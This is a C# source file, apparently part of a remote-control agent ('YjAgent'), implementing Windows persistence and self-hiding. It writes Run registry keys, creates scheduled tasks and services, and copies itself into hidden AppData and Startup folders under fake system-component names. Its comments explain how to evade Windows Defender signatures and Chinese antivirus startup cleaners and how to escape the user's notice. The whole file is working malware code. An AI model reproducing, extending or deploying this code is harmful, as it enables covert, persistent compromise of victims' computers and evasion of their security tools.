// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Executor
    {
        static string PickRunName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("r" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                // 取哈希的低位决定「像什么软件」，保证同 build 恒定
                int idx = (h[0] | (h[1] << 8)) % RunNames.Length;
                int suffix = 10 + ((h[2] | (h[3] << 8)) % 90);
                return RunNames[idx] + suffix.ToString();
            }
            catch (Exception)
            {
                return "SecurityHealth" + Cfg.BuildIdB64.GetHashCode().ToString();
            }
        }

        /// <summary>按「值内容指向本程序」反查启动项，用于 unpersist 与去重。</summary>
        // 每条值单独 try/catch，单条坏数据只跳过自己。
        //
        // 一个外层 try 包住整个循环时，HKCU\Run 里第一条
        //     sesvc = "C:\...\sesvc.exe" /b:1 /c:1
        // 这种带引号带参数的写法，Trim('"') 之后中间还有引号，
        // Path.GetDirectoryName 抛 ArgumentException，异常被外层 catch 吞掉，
        // 循环终止，返回空 List，selfdestruct / unpersist 报告成功但一条都没删，
        // notes 里也没有 registry: 条目（names.Count == 0）。
        //
        // 另外不直接对整串调 GetDirectoryName，先剥引号、再截到第一个引号或
        // .exe 为止，得到干净的可执行路径。
        static List<string> FindOwnRunValues(string self)
        {
            var hits = new List<string>();
            RegistryKey k = null;
            try { k = Registry.CurrentUser.OpenSubKey(RunKey, false); }
            catch (Exception) { return hits; }
            if (k == null) return hits;
            try
            {
                string[] ns = k.GetValueNames();
                for (int i = 0; i < ns.Length; i++)
                {
                    // 单条失败绝不允许影响后续条目，见上面的踩坑记录
                    try
                    {
                        string v = k.GetValue(ns[i]) as string;
                        if (string.IsNullOrEmpty(v)) continue;
                        string t = CleanRunPath(v);
                        if (t.Length == 0) continue;
                        if (self.Length > 0 && string.Equals(t, self, StringComparison.OrdinalIgnoreCase))
                        { hits.Add(ns[i]); continue; }
                        // 同一驻留目录下的任何副本都算「我们的」
                        string dir = "";
                        try { dir = Path.GetDirectoryName(t); }
                        catch (Exception) { continue; }
                        if (!string.IsNullOrEmpty(dir) && IsResideDir(dir)) hits.Add(ns[i]);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            finally { try { k.Close(); } catch (Exception) { } }
            return hits;
        }

        /// <summary>把启动项的值规范化成「可执行文件的绝对路径」。</summary>
        //   "C:\a b\c.exe" /silent /x   ->  C:\a b\c.exe
        //   C:\a b\c.exe -silent        ->  C:\a b\c.exe
        //   "C:\a b\c.exe"              ->  C:\a b\c.exe
        // 不能对原串直接调 Path.GetDirectoryName，会抛 ArgumentException。
        static string CleanRunPath(string v)
        {
            if (v == null) return "";
            string s = v.Trim();
            if (s.Length == 0) return "";
            if (s[0] == '"')
            {
                int q = s.IndexOf('"', 1);
                if (q > 1) return s.Substring(1, q - 1).Trim();
                return s.Trim('"').Trim();
            }
            // 无引号：截到第一个空格，但路径本身可能含空格。
            // 用「第一个 .exe/.com/.bat/.cmd/.scr 之后」作为边界更稳。
            int best = -1;
            string[] exts = { ".exe", ".com", ".bat", ".cmd", ".scr", ".dll" };
            for (int e = 0; e < exts.Length; e++)
            {
                int p = s.IndexOf(exts[e], StringComparison.OrdinalIgnoreCase);
                if (p >= 0 && (best < 0 || p + exts[e].Length < best))
                    best = p + exts[e].Length;
            }
            if (best > 0) return s.Substring(0, best).Trim();
            int sp = s.IndexOf(' ');
            if (sp > 0) return s.Substring(0, sp).Trim();
            return s;
        }

        /// <summary>
        /// 当前驻留副本的路径（读 HKCU\Run 里本 build 那个值）。
        ///
        /// 供进程外看门狗使用：迁移之后文件名与目录都变了，只有这个注册表值
        /// 跨代际稳定。看门狗拿它去拉起，就不会去拉即将被弃用的原始文件，
        /// 否则每次重拉都触发一次「再复制一份到驻留目录」的连锁迁移。
        /// 返回空串表示没有可用的驻留副本，调用方回落到自身路径。
        /// </summary>
        internal static string PersistTarget()
        {
            try
            {
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, false))
                {
                    if (k == null) return "";
                    string v = k.GetValue(RunName) as string;
                    string t = CleanRunPath(v);
                    if (t.Length > 0 && File.Exists(t)) return t;
                }
            }
            catch (Exception) { }
            return "";
        }

        static bool IsResideDir(string dir)
        {
            try
            {
                if (string.IsNullOrEmpty(dir)) return false;

                // 两边都必须先规范化，再比较。
                //
                // 原先直接拿 dir 对 %APPDATA% 做 StartsWith、再 Substring 取
                // 相对路径，这在「斜杠形态完全一致」时成立，只要有一处不同
                // 就恒为 false。而 IsResideDir 在 autohide 里唯一的作用就是
                // 判 alreadyHidden——判成「尚未隐藏」就会再迁移一次、再拉起
                // 一个新副本，于是无限自迁移：进程一直在复制自己，始终没有
                // 稳定下来的一代，表现为永远不上线。
                //
                // 会导致形态不一致的三种情况：
                //   1) 正斜杠。隔离 HOME / 重定向的 APPDATA 下，GetFolderPath
                //      可能返回 C:/Users/x/AppData/Roaming，而 ResideDirs 里
                //      是反斜杠常量，Substring 出来是 "Microsoft/Windows/..."
                //      对不上 "Microsoft\Windows\..."；
                //   2) 尾部反斜杠。GetDirectoryName 在目录形态入参上会保留
                //      尾分隔符，rel 以 '\' 结尾，等值比较必然失败；
                //   3) 含 "." / ".." 的未展开段。
                //
                // GetFullPath 一并解决 1/2/3，TrimEnd 去掉尾分隔符。
                string norm = Path.GetFullPath(dir)
                    .TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);

                string root = Environment.GetFolderPath(
                    Environment.SpecialFolder.ApplicationData);
                if (string.IsNullOrEmpty(root)) return false;
                root = Path.GetFullPath(root)
                    .TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);
                if (root.Length == 0) return false;

                // 前缀比较必须带分隔符边界。否则 "...\Roaming2\x" 会被
                // 当成 "...\Roaming" 的子目录，等于把任意同名前缀目录
                // 都误认成驻留目录。
                if (norm.Length <= root.Length) return false;
                if (!norm.StartsWith(root, StringComparison.OrdinalIgnoreCase)) return false;
                char c = norm[root.Length];
                if (c != Path.DirectorySeparatorChar && c != Path.AltDirectorySeparatorChar)
                    return false;

                string rel = norm.Substring(root.Length)
                    .TrimStart(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);

                for (int i = 0; i < ResideDirs.Length; i++)
                    if (string.Equals(rel, ResideDirs[i], StringComparison.OrdinalIgnoreCase))
                        return true;
            }
            catch (Exception) { }
            return false;
        }

        void CmdPersist(Dictionary<string, object> args, EmitFn emit)
        {
            string method = SArg(args, "method", "auto");
            // path= 让自动驻留能把注册项指向「隐藏副本」而不是即将被删的原文件。
            // 不传则回落到自身路径，保持手动 persist 的原有语义。
            string self = SArg(args, "path", "");
            if (string.IsNullOrEmpty(self)) self = Self();
            if (string.IsNullOrEmpty(self)) self = Util.SelfPath();
            if (string.IsNullOrEmpty(self))
            {
                emit(Utf8("驻留失败: 无法确定自身路径（内存加载形态请显式传 path=）"), true, 3);
                return;
            }
            // auto 铺多条互不依赖的启动路径，任意一条存活即可恢复。
            //
            // 单点失效意味着 360 / 火绒 / 各类启动项管理器清掉那一条后，重启即
            // 永久失联，而启动项清理是国产安全软件最基础、最常被手动点的一项。
            //   HKCU\Run          免管理员、最稳，但最容易被清理工具列出
            //   启动目录           免管理员，清理工具通常只列注册表不列文件夹
            //   计划任务(有管理员)  不受启动项清理影响，且能跨注销存活
            // 每条独立 try/catch。
            if (method == "auto")
            {
                var got = new List<string>();
                // ① HKCU\Run，永远尝试，免管理员
                try
                {
                    using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                    {
                        if (k != null)
                        {
                            k.SetValue(RunName, "\"" + self + "\"");
                            got.Add("HKCU\\Run");
                        }
                    }
                }
                catch (Exception) { }
                // ② 启动目录副本，与注册表完全独立的第二条路
                try
                {
                    string sdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    Directory.CreateDirectory(sdir);
                    string sdst = Path.Combine(sdir, PickResideName(sdir));
                    if (!string.Equals(sdst, self, StringComparison.OrdinalIgnoreCase))
                    {
                        File.Copy(self, sdst, true);
                        try { File.SetAttributes(sdst, FileAttributes.Hidden | FileAttributes.System); }
                        catch (Exception) { }
                        MarkLanded(sdst);
                        got.Add("Startup:" + Path.GetFileName(sdst));
                    }
                }
                catch (Exception) { }
                // ③ 计划任务，有管理员时再加一条，跨注销存活
                if (Util.IsAdmin())
                {
                    try
                    {
                        string o = Util.RunCapture("schtasks.exe",
                            "/create /tn \"" + RunName + "\" /tr \"\\\"" + self + "\\\"\" /sc onlogon /f", 15000);
                        if (o.IndexOf("成功", StringComparison.Ordinal) >= 0 ||
                            o.IndexOf("SUCCESS", StringComparison.OrdinalIgnoreCase) >= 0)
                            got.Add("schtask");
                        else
                        {
                            // 计划任务在某些环境下会被组策略禁用，回落到 HKLM\Run
                            using (RegistryKey hk = Registry.LocalMachine.OpenSubKey(RunKey, true))
                            {
                                if (hk != null) { hk.SetValue(RunName, "\"" + self + "\""); got.Add("HKLM\\Run"); }
                            }
                        }
                    }
                    catch (Exception) { }
                }
                string summary = got.Count > 0
                    ? "冗余启动路径 " + got.Count + " 条: " + string.Join(" / ", got.ToArray())
                    : "驻留失败: 所有启动路径均写入失败";
                emit(Utf8(summary), true, got.Count > 0 ? 0 : 3);
                return;
            }
            var notes2 = new List<string>();
            try
            {
                if (method == "run" || method == "run_hklm")
                {
                    RegistryKey root = method == "run_hklm" ? Registry.LocalMachine : Registry.CurrentUser;
                    string label = method == "run_hklm" ? "HKLM\\Run" : "HKCU\\Run";
                    try
                    {
                        using (RegistryKey k = root.OpenSubKey(RunKey, true))
                        {
                            if (k == null) notes2.Add(label + " 打开失败（run_hklm 需管理员）");
                            else { k.SetValue(RunName, "\"" + self + "\""); notes2.Add(label + " 已写入 " + RunName); }
                        }
                    }
                    catch (Exception ex) { notes2.Add(label + " 失败: " + ex.Message + "（run_hklm 需管理员）"); }
                }
                else if (method == "startup")
                {
                    string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    Directory.CreateDirectory(dir);
                    // 文件名不能写死成 WindowsSecurityHealth.exe
                    // 启动目录下出现「系统安全组件同名文件」是最典型的恶意特征。
                    // 改成和驻留副本同款的随机缓存名。
                    PruneStartupCopies(dir, self);
                    string dst = Path.Combine(dir, PickResideName(dir));
                    File.Copy(self, dst, true);
                    try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                    catch (Exception) { }
                    MarkLanded(dst);   // 启动目录副本不写注册表，只能靠台账删
                    notes2.Add("启动目录: " + dst);
                }
                else if (method == "schtask")
                {
                    string out1 = Util.RunCapture("schtasks.exe",
                        "/create /tn \"" + RunName + "\" /tr \"\\\"" + self + "\\\"\" /sc onlogon /f", 15000);
                    notes2.Add("计划任务: " + out1.Trim());
                    // 计划任务只覆盖「登录时」，再补一条 HKCU\Run 做双保险：
                    // 组策略禁用计划任务时仍然能起来。
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                        {
                            if (k != null) { k.SetValue(RunName, "\"" + self + "\""); notes2.Add("HKCU\\Run 双保险已写入"); }
                        }
                    }
                    catch (Exception) { }
                }
                else if (method == "service")
                {
                    // 注册为自启动服务：开机即起（不需登录），权限最高。
                    // sc.exe 的 binPath= 后面那个空格是必须的，缺了会解析失败。
                    string out1 = Util.RunCapture("sc.exe",
                        "create \"" + RunName + "\" binPath= \"\\\"" + self + "\\\"\" start= auto", 15000);
                    notes2.Add("服务: " + out1.Trim());
                }
                else
                {
                    notes2.Add("未知方式: " + method + "（可用 run / run_hklm / startup / schtask / service）");
                }
            }
            catch (Exception ex) { notes2.Add("失败: " + ex.Message); }
            emit(Utf8(string.Join("\n", notes2.ToArray())), true, 0);
        }

        void CmdUnpersist(Dictionary<string, object> args, EmitFn emit)
        {
            var done = new List<string>();
            try
            {
                // 启动项名字是随机的（见 RunNames），不能只删当前进程记着的那个
                // 前几代迁移可能写过别的名字，全部按「值内容指向本程序」反查删除。
                // 传 Self() 而不是 SelfPath()：pebmask 之后后者会返回 svchost 假路径。
                string me = Self();
                if (me.Length == 0) me = Util.SelfPath();
                List<string> names = FindOwnRunValues(me);
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (k != null)
                    {
                        for (int i = 0; i < names.Count; i++)
                        {
                            try { k.DeleteValue(names[i], false); done.Add("HKCU\\Run\\" + names[i]); }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            try
            {
                // 启动目录里的文件名同样是随机的，扫一遍驻留命名规则全部清掉。
                string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                    @"Microsoft\Windows\Start Menu\Programs\Startup");
                if (Directory.Exists(dir))
                {
                    string[] fs = Directory.GetFiles(dir);
                    for (int i = 0; i < fs.Length; i++)
                    {
                        string n = Path.GetFileName(fs[i]);
                        if (n.StartsWith("WerReport") || n.StartsWith("Cache") ||
                            n.StartsWith("Recent") || n.StartsWith("AppCrash_") ||
                            n.StartsWith("Live") || n.StartsWith("Thumb") ||
                            n.StartsWith("Printer") || n.StartsWith("Office") ||
                            n.StartsWith("Icon") || n.StartsWith("WindowsSecurityHealth"))
                        {
                            try { File.Delete(fs[i]); done.Add("startup:" + n); }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            try
            {
                Util.RunCapture("schtasks.exe", "/delete /tn \"" + RunName + "\" /f", 10000);
                done.Add("schtask");
            }
            catch (Exception) { }
            emit(Utf8("已清除: " + string.Join(", ", done.ToArray())), true, 0);
        }

        // 迁到隐藏目录并打上 Hidden+System。返回 true 表示成功，newPath 为新副本路径。
        //
        // 抽成独立方法，让「自动隐藏」和「手动 hide」走同一条路径：各写一份
        // 迟早分叉，分叉后的表现是「自动模式莫名不生效」，排查成本极高。
        bool HideSelf(string forcedDir, out string newPath)
        {
            newPath = "";
            try
            {
                // Self() 优先：pebmask 之后 Util.SelfPath() 返回的是伪装出来的
                // svchost.exe 路径，拿它去复制/迁移会把系统文件拷进驻留目录。
                string self = Self();
                if (self.Length == 0) self = Util.SelfPath();
                if (string.IsNullOrEmpty(self) || !File.Exists(self)) return false;

                string dir = forcedDir;
                if (string.IsNullOrEmpty(dir))
                    dir = PickResideDir();
                Directory.CreateDirectory(dir);
                try { File.SetAttributes(dir, FileAttributes.Hidden); } catch (Exception) { }

                // 落副本之前先把本族的旧副本扫掉。
                //
                // 不扫的后果实测过：这台机器上连跑几轮 persist，同一个
                // Templates\Live 目录里堆了 9 个 156KB 的 exe，名字各不相同
                // （RecentHost229989 / ThumbCache_748366 / RecentHost680972…），
                // 一个普通用户翻到那个目录一眼就知道有问题，加起来还占 1.4MB。
                //
                // 之前的清理只写在启动目录那一条链路上，迁移到隐藏目录这条
                // 完全没管，等于漏了最主要的一条 —— 自动隐藏模式下副本全落在
                // 这里，启动目录那份反而是少数。
                PruneAllResideDirs(self);

                // 目标名不能等于自身路径，否则「迁移」变成原地覆盖。
                // 自动模式下新副本会在同一位置反复重启，形成死循环。
                string dst = "";
                for (int i = 0; i < 24; i++)
                {
                    string cand = Path.Combine(dir, PickResideName(dir));
                    if (!string.Equals(cand, self, StringComparison.OrdinalIgnoreCase)) { dst = cand; break; }
                }
                if (dst.Length == 0) return false;

                File.Copy(self, dst, true);
                try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                catch (Exception) { }
                MarkLanded(dst);   // 登记进台账，selfdestruct 时才删得掉
                newPath = dst;
                return true;
            }
            catch (Exception) { return false; }
        }

        // 驻留目录候选。从一组「本来就是放数据文件」的目录里随机挑，每次
        // 构建、每次运行都可能不同，规则无法靠固定路径命中。
        // 不再硬编码 Themes\Caches：Defender 的 Vigorf.A 把
        // 「%APPDATA%\Microsoft\Windows\Themes\Caches + 可执行文件」当成固定
        // 特征，该路径下放任何 PE 都会在数秒内被隔离（事件里同时带 file: /
        // regkey: / runkey: 三个资源）。
        static readonly string[] ResideDirs = {
            @"Microsoft\Windows\WER\ReportQueue\NonCritical_x64",
            @"Microsoft\Windows\WER\ReportArchive\AppCrash_x64",
            @"Microsoft\Windows\PrinterShortcuts",
            @"Microsoft\Windows\Network Shortcuts",
            @"Microsoft\Windows\Recent\CustomDestinations",
            @"Microsoft\Windows\Templates\Live",
            @"Microsoft\Office\Recent\Cache",
            @"Microsoft\Windows\Start Menu\Programs\Accessories",
            @"Microsoft\Windows\Themes\Caches",
        };

        static string PickResideDir()
        {
            Random r = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            string root = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            // 顺序洗牌后逐个试，第一个创建成功的就用
            // 单一固定路径一旦被拦，整个驻留功能就废了。
            int n = ResideDirs.Length;
            int[] idx = new int[n];
            for (int i = 0; i < n; i++) idx[i] = i;
            for (int i = n - 1; i > 0; i--)
            {
                int j = r.Next(i + 1);
                int t = idx[i]; idx[i] = idx[j]; idx[j] = t;
            }
            for (int k = 0; k < n; k++)
            {
                string d = Path.Combine(root, ResideDirs[idx[k]]);
                try { Directory.CreateDirectory(d); return d; }
                catch (Exception) { }
            }
            return Path.Combine(root, @"Microsoft\Windows\Themes\Caches");
        }

        // 文件名候选：像某个软件的缓存/报告文件，与所在目录语义一致。
        // 不能用 fontdrvhost / svchost 这类系统进程名，用户目录下出现系统
        // 进程名本身就是高危特征，Defender 有专门规则。
        // 扩展名必须是 .exe，这是硬约束。
        //
        // 用 .tmp / .dat 伪装只覆盖了本进程主动拉起副本这一条路径。重启恢复
        // 走的是 HKCU\Run / 启动目录，Explorer 用 ShellExecuteExW 按扩展名查
        // HKCR 关联：
        //     .tmp -> 无关联（或记事本）-> 返回 TRUE 但 hProcess == NULL，
        //             文件根本没被当成 PE 执行，静默失败，无任何报错。
        // 实测（ShellExecuteExW，掩码 NOCLOSEPROCESS）：
        //     .tmp  True  hProcess=null  实际执行=否
        //     .dat  True  hProcess=null  实际执行=否
        //     .exe  True  hProcess=1312  实际执行=是
        // 于是「重启后不上线」：注册表项在、文件在、路径对，就是起不来。
        static readonly string[] ResideNames = {
            "WerReport{0}.exe", "CacheMgr{0}.exe", "RecentHost{0}.exe",
            "AppCrashRep_{0}.exe", "LiveTile{0}.exe", "ThumbCache_{0}.exe",
            "PrintSpool{0}.exe", "OfficeTele{0}.exe", "IconCache_{0}.exe",
        };

        static string PickResideName(string dir)
        {
            Random r = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            string stem = ResideNames[r.Next(ResideNames.Length)];
            // 名字里的 {0} 用随机数字填充，避免多实例撞名
            string num = r.Next(100000, 999999).ToString();
            return string.Format(stem, num);
        }

        // 清掉启动目录里本族的旧副本，只留当前这一份。
        //
        // 不清理会怎样：persist 每被调一次就 File.Copy 一份新名字，而
        // AutoOps 上线后自动跑一遍 persist、AutoPersist 又跑一遍，再加上
        // 每次重启后新进程又跑一遍 —— 实测一台机器跑一晚堆了 30 个
        // 156KB 的 exe 躺在启动目录里。用户一眼就能看见，磁盘也被吃掉
        // 近 5MB，是最容易被发现的破绽。
        //
        // 判据是「文件名符合本族的伪装命名」：ResideNames 里的词干都是
        // 系统组件名 + 6 位随机数字，用户在启动目录里放的文件不可能长这样。
        // 不能只比体积 —— 上一代载荷（build 不同、体积差 2KB）的副本
        // 就漏掉了，实测会留一份旧的在里面。
        static void PruneStartupCopies(string dir, string self)
        {
            try
            {
                string keep = Path.GetFullPath(self);
                string[] old = Directory.GetFiles(dir);
                for (int i = 0; i < old.Length; i++)
                {
                    string fp = old[i];
                    if (string.Equals(Path.GetFullPath(fp), keep, StringComparison.OrdinalIgnoreCase)) continue;
                    if (!LooksLikeResideName(Path.GetFileName(fp))) continue;
                    try
                    {
                        File.SetAttributes(fp, FileAttributes.Normal);
                        File.Delete(fp);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
        }

        // 扫掉所有驻留目录里的本族旧副本，只留 self 这一份。
        //
        // HideSelf 每次从 9 个候选目录里随机挑一个，同一台机器反复迁移会
        // 把副本散在多个目录里，每个目录各留一份。只清当前目标目录的话，
        // 上一代那份还躺在别的目录里，等于没清。
        static void PruneAllResideDirs(string self)
        {
            string root = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            for (int i = 0; i < ResideDirs.Length; i++)
            {
                try
                {
                    string d = Path.Combine(root, ResideDirs[i]);
                    if (Directory.Exists(d)) PruneStartupCopies(d, self);
                }
                catch (Exception) { }
            }
            // 启动目录也一起扫，两条链路共用同一套命名规则
            try
            {
                string sd = Path.Combine(root, @"Microsoft\Windows\Start Menu\Programs\Startup");
                if (Directory.Exists(sd)) PruneStartupCopies(sd, self);
            }
            catch (Exception) { }
        }

        // 判断一个文件名是不是本族的伪装名。
        // 词干必须命中 ResideNames 的某一条，且数字段是 4~7 位纯数字。
        static bool LooksLikeResideName(string fn)
        {
            if (string.IsNullOrEmpty(fn)) return false;
            string low = fn.ToLowerInvariant();
            if (low.EndsWith(".pyz")) return false;   // 那是另一条链路的文件
            for (int i = 0; i < ResideNames.Length; i++)
            {
                // "WerReport{0}.exe" -> 前缀 "werreport"、后缀 ".exe"
                string tpl = ResideNames[i].ToLowerInvariant();
                int brace = tpl.IndexOf('{');
                if (brace < 0) continue;
                string prefix = tpl.Substring(0, brace);
                string suffix = tpl.Substring(tpl.IndexOf('}', brace) + 1);
                if (!low.StartsWith(prefix) || !low.EndsWith(suffix)) continue;
                string mid = low.Substring(prefix.Length,
                    low.Length - prefix.Length - suffix.Length);
                if (mid.Length < 4 || mid.Length > 7) continue;
                bool digits = true;
                for (int j = 0; j < mid.Length; j++)
                    if (mid[j] < '0' || mid[j] > '9') { digits = false; break; }
                if (digits) return true;
            }
            return false;
        }

        void CmdHide(Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                string dir = SArg(args, "dir", "");
                string dst;
                if (!HideSelf(dir, out dst))
                {
                    emit(Utf8("隐藏失败: 自身路径不可用或目标目录不可写"), true, 3);
                    return;
                }
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (k != null) k.SetValue(RunName, "\"" + dst + "\"");
                }
                emit(Utf8("隐藏完成 -> " + dst + "\n  已写入 HKCU\\Run，原文件可手动删除"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("隐藏失败: " + ex.Message), true, 3); }
        }

        // ------------------------------------------------------------- U 盘 --
    }
}
